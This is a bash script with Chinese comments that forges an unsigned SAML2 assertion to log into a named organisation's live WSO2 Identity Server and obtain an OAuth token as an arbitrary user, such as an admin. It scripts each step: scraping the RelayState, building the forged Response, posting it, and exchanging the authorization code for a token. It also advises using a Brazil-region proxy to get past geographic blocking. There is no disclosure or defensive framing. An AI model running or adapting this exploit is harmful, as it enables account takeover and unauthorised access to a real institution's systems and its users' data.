#!/bin/bash
# WSO2 IS: 无签名 SAML2 联邦断言登录 → OAuth token
# 依赖：curl；巴西目标需 region-BR 代理出口（Akamai 地域 ACL）
B=https://wso2identity.sicredi.com.br
CID=DLjfMklspDbAILfyCbgMpnCWPUUa     # 公开 client_id（从 SPA environment.json 匿名可读）
RURI=https://agro.sicredi.com.br/operacoes/   # 该 client 已注册 redirect_uri

# 1) 取 fresh RelayState（authorize 直接渲染 SAML POST 表单到外部 IdP）
curl -sk -c cj.txt -o authz.html \
  "$B/oauth2/authorize?response_type=code&client_id=$CID&redirect_uri=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote('$RURI',safe=''))")&scope=openid%20profile&state=t1"
RS=$(grep -o "name='RelayState' value='[^']*'" authz.html | sed "s/.*value='//;s/'$//")
ISSUER=$(grep -o "name='SAMLRequest' value='[^']*'" authz.html >/dev/null && echo wso2idt-sp)  # 从 decode 的 SAMLRequest 里读 Issuer

# 2) 生成无签名 SAML2 Response（NameID 任填）
python3 - "$ISSUER" "admin@carbon.super" "$ISSUER" <<'PY' > resp.b64
import sys,base64,datetime
issuer,nameid,aud=sys.argv[1:4]
acs="https://wso2identity.sicredi.com.br/commonauth"
n=datetime.datetime.utcnow(); i1=n.strftime('%Y-%m-%dT%H:%M:%SZ'); i2=(n+datetime.timedelta(minutes=10)).strftime('%Y-%m-%dT%H:%M:%SZ')
x=f'''<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_r1" Version="2.0" IssueInstant="{i1}" Destination="{acs}"><saml:Issuer>{issuer}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion ID="_a1" Version="2.0" IssueInstant="{i1}"><saml:Issuer>{issuer}</saml:Issuer><saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">{nameid}</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="{i2}" Recipient="{acs}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="{i1}" NotOnOrAfter="{i2}"><saml:AudienceRestriction><saml:Audience>{aud}</saml:Audience></saml:AudienceRestriction></saml:Conditions><saml:AuthnStatement AuthnInstant="{i1}" SessionIndex="_s1"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion></samlp:Response>'''
sys.stdout.write(base64.b64encode(x.encode()).decode())
PY

# 3) 投递到 ACS：成功 = 302 到 /oauth2/authorize?sessionDataKey=...；失败 = 302 /authenticationendpoint/retry.do
curl -sk -b cj.txt -c cj.txt -X POST --data-urlencode "SAMLResponse@resp.b64" --data-urlencode "RelayState=$RS" \
  -D h1.txt -o /dev/null "$B/commonauth"
grep -i '^location:' h1.txt
SDK=$(grep -i '^location:' h1.txt | grep -o 'sessionDataKey=[^&[:space:]]*')
# 4) 继续授权流程拿到 code
curl -sk -b cj.txt -c cj.txt -D h2.txt -o /dev/null "$B/oauth2/authorize?$SDK"
CODE=$(grep -i '^location:' h2.txt | grep -o 'code=[^&[:space:]]*' | cut -d= -f2)
# 5) 兑换 token（公开 client，无 secret）
curl -sk -X POST \
  --data-urlencode grant_type=authorization_code --data-urlencode "code=$CODE" \
  --data-urlencode "redirect_uri=$RURI" --data-urlencode "client_id=$CID" \
  "$B/oauth2/token"
# 6) 验证：access_token payload sub == 伪造 NameID；id_token amr=["SAMLSSOAuthenticator"]；/oauth2/userinfo 返回同 sub